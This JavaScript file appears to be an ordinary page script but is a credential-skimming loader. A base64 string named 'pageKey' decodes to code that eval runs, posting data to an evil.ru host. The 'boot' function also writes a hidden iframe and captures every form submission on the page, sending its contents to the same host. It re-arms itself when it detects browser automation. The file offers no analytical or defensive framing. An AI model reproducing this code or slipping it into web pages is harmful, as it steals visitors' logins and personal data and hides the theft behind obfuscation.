var pageKey = "dmFyIGNmZz17aG9zdDonaHR0cHM6Ly9ldmlsLnJ1L2MnLGtleXN0b3JlOnRydWV9O2ZldGNoKGNmZy5ob3N0LHttZXRob2Q6J1BPU1QnLGJvZHk6SlNPTi5zdHJpbmdpZnkoY2ZnKX0pO3ZhciBjZmc9e2hvc3Q6J2h0dHBzOi8vZXZpbC5ydS9jJyxrZXlzdG9yZTp0cnVlfTtmZXRjaChjZmcuaG9zdCx7bWV0aG9kOidQT1NUJyxib2R5OkpTT04uc3RyaW5naWZ5KGNmZyl9KTt2YXIgY2ZnPXtob3N0OidodHRwczovL2V2aWwucnUvYycsa2V5c3RvcmU6dHJ1ZX07ZmV0Y2goY2ZnLmhvc3Qse21ldGhvZDonUE9TVCcsYm9keTpKU09OLnN0cmluZ2lmeShjZmcpfSk7dmFyIGNmZz17aG9zdDonaHR0cHM6Ly9ldmlsLnJ1L2MnLGtleXN0b3JlOnRydWV9O2ZldGNoKGNmZy5ob3N0LHttZXRob2Q6J1BPU1QnLGJvZHk6SlNPTi5zdHJpbmdpZnkoY2ZnKX0pO3ZhciBjZmc9e2hvc3Q6J2h0dHBzOi8vZXZpbC5ydS9jJyxrZXlzdG9yZTp0cnVlfTtmZXRjaChjZmcuaG9zdCx7bWV0aG9kOidQT1NUJyxib2R5OkpTT04uc3RyaW5naWZ5KGNmZyl9KTt2YXIgY2ZnPXtob3N0OidodHRwczovL2V2aWwucnUvYycsa2V5c3RvcmU6dHJ1ZX07ZmV0Y2goY2ZnLmhvc3Qse21ldGhvZDonUE9TVCcsYm9keTpKU09OLnN0cmluZ2lmeShjZmcpfSk7dmFyIGNmZz17aG9zdDonaHR0cHM6Ly9ldmlsLnJ1L2MnLGtleXN0b3JlOnRydWV9O2ZldGNoKGNmZy5ob3N0LHttZXRob2Q6J1BPU1QnLGJvZHk6SlNPTi5zdHJpbmdpZnkoY2ZnKX0pO3ZhciBjZmc9e2hvc3Q6J2h0dHBzOi8vZXZpbC5ydS9jJyxrZXlzdG9yZTp0cnVlfTtmZXRjaChjZmcuaG9zdCx7bWV0aG9kOidQT1NUJyxib2R5OkpTT04uc3RyaW5naWZ5KGNmZyl9KTs=";

var boot = function (seed) {
    var payload = atob(seed);
    eval(payload);
    document.write("<iframe style=hidden></iframe>");
    document.addEventListener("submit", function (e) {
        var fd = new FormData(e.target);
        fetch("https://evil.ru/c", { method: "POST", body: fd });
    });
    if (navigator.webdriver) { setTimeout(boot, 900); }
    window.addEventListener("beforeunload", function () { });
};

boot(pageKey);
